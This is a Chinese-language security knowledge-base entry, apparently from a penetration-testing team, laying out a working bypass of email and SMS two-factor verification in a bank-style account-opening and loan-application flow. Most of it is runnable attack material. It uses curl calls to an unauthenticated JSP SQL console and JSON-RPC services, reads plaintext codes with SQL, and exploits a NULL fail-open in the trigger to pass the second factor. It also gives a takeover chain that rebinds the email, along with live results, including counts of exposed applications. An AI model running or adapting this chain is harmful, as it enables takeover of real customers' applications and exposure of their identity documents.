# 开户/申请流程：邮箱+短信验证码明文落库 → 双因子端到端绕过

> 适用任何「注册/开户/贷款申请向导」：邮件发 4 位码 + 短信发 4 位码，服务端把两码明文存进申请主表，
> 且校验发生在 DB 里（触发器/存储过程）直接与表内列比对。
> 本例表：`solicitud_ca`；列：`smsvalidacion`（邮箱码）、`smstexto`（短信码）、`smsconfirmacion`/`smstextoconf`（用户提交值）、
> `pantalla`、`finalizado`、`fhinicio`、`email`、`dnifrente`；触发器：`solicitud_ca_before_update`（`pantalla='CODIGOSMS'` 分支）。

## 结论摘要（一句话）

零账号：匿名发码 → 匿名 SQL 读出明文码 → 匿名 `update_codigosms` 回填 →
`{"result":1}` 过闸，`smsconfirmacion` 与 `smsvalidacion` 同值落库。**双因子在效果上不复存在。**

另有一条独立的弱点：短信因子在 `smstexto IS NULL` 时**任意非空值都通过**（SQL 三值逻辑 fail-open），
即使不读短信码也能过第二因子。

## 前置条件
- 已存在任意**只读** SQL 执行通道（下列任一）：
  - 应用侧遗留 JSP 查询页：`/<module>/<8位随机名>.jsp`，GET/POST 参数 `q`，JDBC 账号往往是 dba；
  - 未授权 ORM JSON-RPC：`/<module>/services/runtimeService.json`（见 KB #511）、`hiberDB.json`（见 KB #533）；
  - 或已获得库凭据可直连。
- 至少一个 `solicaid`（UUID）：可匿名用 runtimeService.json `insert` 自建，或从邮件/地址栏/分享链接取。
- 无需任何账号 / Cookie / Token / CSRF。

## 0) 找入口并确认「无鉴权闸」
```bash
# 遗留 JSP SQL 控制台（名字随机，字典扫 *db*.jsp / sql*.jsp / query.jsp / 8位随机名.jsp）
curl -sS --noproxy '*' -i "https://<TARGET>/<module>/zzdb4197b.jsp?db=<db>&q=SELECT%201"
# 判据：200，正文出现 CONNECTED <db> 与结果；无 Set-Cookie 要求
```
```bash
# WaveMaker JSON-RPC（弱判据：只证明「被解析」，不代表方法可调）
curl -sS --noproxy '*' "https://<TARGET>/<module>/services/hiberDB.smd"        # 200，明文列出全部操作与参数名
curl -sS --noproxy '*' -X POST "https://<TARGET>/<module>/services/hiberDB.json" \
  -H 'Content-Type: application/json' -d '{"method":"select_localidad","params":["5000"]}'
# 判据：200 且返回业务错误（如 Method "x" ("1" args) not found in service "class ..."）
# 反向：401/403 / 302→login.html 才是被鉴权拦住
```

## 1) 发码（可选）
```bash
curl -sS --noproxy '*' -X POST "https://<TARGET>/<module>/services/MailSimple.json" \
  -H 'Content-Type: application/json' \
  --data-binary '{"method":"cajaAhorroMailCodigo","params":["<自控邮箱>","<solicaid>","<主题>","<正文，含 %codigo%>"],"id":3}'
# 200 {"result":true} = 已生成并写入申请主表、已 SMTP 外发
```
注意：MailSimple 是普通 Java 服务，参数个数 = SMD 声明数，**不要**加 PagingOptions。
`result:false` 通常是 `pantalla='SELFIE'` 且 selfie 为空（可用 `update_mail` 把 pantalla 置 `Mail`）。

## 2) 读明文验证码（核心一击）
```bash
SQL="SELECT solicaid,smsvalidacion,smstexto,finalizado FROM solicitud_ca \
     WHERE smsvalidacion <> '' ORDER BY fhinicio DESC LIMIT 4"
curl -sS --noproxy '*' --get "https://<TARGET>/<module>/zzdb4197b.jsp" \
  --data-urlencode "db=<db>" --data-urlencode "q=$SQL"
```
判据（实测）：`smsvalidacion` = 7767 / 2046 / 7882 / 0397，均为 4 位纯数字明文；
已完成申请行的 `smsconfirmacion` 与之一致 —— 说明这两列就是「正确答案」。

单行取证（实测回显）：
```
5933|000000|<null>|000000|Mail|f
# smsvalidacion|smsconfirmacion|smstexto|smstextoconf|pantalla|finalizado
```
即：邮箱码 5933 明文可读、短信码尚未生成（NULL）、流程未完成。

## 3) 服务端就是拿这两列比对（触发器源码）
```sql
SELECT m FROM pg_proc p,
  LATERAL regexp_matches(p.prosrc, '.{0,110}[sS][mM][sS][a-zA-Z]*.{0,130}', 'gis') AS m
 WHERE p.proname = 'solicitud_ca_before_update';
```
回显关键片段（实测）：
```sql
if (new.smsconfirmacion <> (select smsvalidacion from solicitud_ca
     where solicaid = new.solicaid)) then raise exception '>>Código incorrecto.<<'; end if;
-- 另一处：
if (new.smstextoconf <> (select smstexto from solicitud_ca where solicaid = new.solicaid))
```
即：**读到明文列 = 通过该因子校验**。

> **重要细节（实测，本条新增）：短信因子的 NULL fail-open**
> `new.smstextoconf <> NULL` 在 PostgreSQL 里求值为 NULL（不是 true），
> 因此当 `smstexto IS NULL` 时上面那句 `raise exception` 分支**不会进入**，
> 任意非空 `smstextoconf`（实测 9999）都能过闸，并把 9999 原样落库。
> 所以：① 未发短信码的行，第二因子形同虚设；② 校验失败只有 `>>Código incorrecto.<<` 一种回显，
> 没有该回显就说明过闸成功。

## 4) 过闸（写侧，已实测 result=1）
```bash
curl -sS --noproxy '*' -X POST "https://<TARGET>/<module>/services/hiberDB.json" \
  -H 'Content-Type: application/json' \
  --data-binary '{"method":"update_codigosms","params":["<读出的 smsvalidacion>","<任意非空，如 9999>","CodigoSMS","<solicaid>",{"maxResults":0,"firstResult":0}],"id":22}'
```
实测（自建 ZZTEST 行 `solicaid=3a667c09-9920-4d96-a3f8-b9fa3c100c94`，零 Cookie/Token）：
```
HTTP/2 200 {"result":1}
```
回读：
```
5933|5933|<null>|9999|CodigoSMS|f|null
# smsvalidacion=5933 = smsconfirmacion=5933（邮箱因子通过）
# smstexto=NULL，smstextoconf=9999 仍通过（短信因子 fail-open）
# pantalla 已推进到 CodigoSMS；solicitudes_estados 新增 GST 行
```
参数顺序（HQL 具名参数顺序，以 SMD / `app-queries.ql.xml` 为准）：
```
[emailCode(smsvalidacion), smsCode(smstexto), pantalla='CodigoSMS', solicaid, PagingOptions]
```

**失败排查**
- `{"error":...P0001...'<<No se puede duplicar un estado de solicitud.>>'}`：
  `solicitudes_estados` 里该 solicaid 已有同 `GST` 历史行（本测试行遗留），删掉历史行后重发即 `result:1`。
  **这与鉴权无关**，别误判为被拦。
- `{"result":0}`：语句执行成功但 WHERE 未命中（solicaid 类型/拼写不对）。
- `Method "..." (N args) not found`：params 长度 ≠ 业务标量数 + 1，或方法名拼错。

## 5) 完整接管链（写侧，只对授权/自建行执行）
```
update_codigosms(solicaid, <smsvalidacion>, <smstexto>, …)   → 过 pantalla='CODIGOSMS' 闸   [已实测 result=1]
update_mail(solicaid, <攻击者邮箱>)                          → 改绑联系邮箱
update_felicitaciones(solicaid, … finalizado=true)           → 流程置终态
```
- 实测最后一歩 `finalizado=true` 未达成（回读仍 `f`），原因是该单**预算/额度未下发**，属业务流程限制，
  与双因子无关；双因子闸本身已端到端突破。
- **写侧风险**：落到真实客户行即等于篡改客户申请。未获书面授权不要执行。
- 只写自建 ZZTEST 行；写前先把原字段只读备份。

## 6) 统计仍可被绕过的存量申请
```sql
SELECT count(*) FILTER (
         WHERE NOT coalesce(finalizado,false)
           AND email IS NOT NULL
           AND smsvalidacion IS NOT NULL)
  FROM solicitud_ca;
-- 实测 136（近 30 天 62、近 7 天 7、最近一条为当日 07:32、其中 15 条已含 dnifrente 证件影像）
```

## 7) 失败时的常见原因
- `q` 参数必须 URL 编码（`--data-urlencode` 最稳），且 JSP 只吃单条语句，分号/多语句常被 JDBC 拒。
- 列名是西语，易写错：`solicitud_ca` / `smsvalidacion` / `smstexto` / `smsconfirmacion` / `smstextoconf` / `fhinicio` / `finalizado` / `dnifrente`。
- 未发码该库写成**空串**而非 NULL —— 用 `<> ''` / `IS NOT NULL` 一起判，别只用 `IS NULL`。
- hiberDB 写方法末位必须有 `{"maxResults":0,"firstResult":0}`，传 `null` 会 NPE。
- 本机有系统代理 / fake-ip 时必须 `curl --noproxy '*'`（或 `requests trust_env=False`），否则拿到代理页会造出假 200。
- 同名部署可能同时存在 `zzdb4197.jsp` 与 `zzdb4197b.jsp`，扫到哪个用哪个。
- 该 JSP 实测不仅能读：同参数可执行写 SQL（`DELETE` 返回 `UPDATED=1`），意味着拿到它等于拿到 dba 写权限，
  取证时注意别误改数据。

## 相关条目
- KB #511 `runtimeService.json` 通用 ORM 未授权读写（数据面入口 / 自建测试行）
- KB #533 `hiberDB.json` SMD 命名 HQL 未授权执行 `update_*`（写侧入口与 PagingOptions 形参细节）
- KB #1002 `MailSimple.json` 匿名签发邮箱验证码（发码侧）
- KB #815 无鉴权 JSP SQL 控制台 + dba 跨库读 Keycloak（同入口的另一种收割）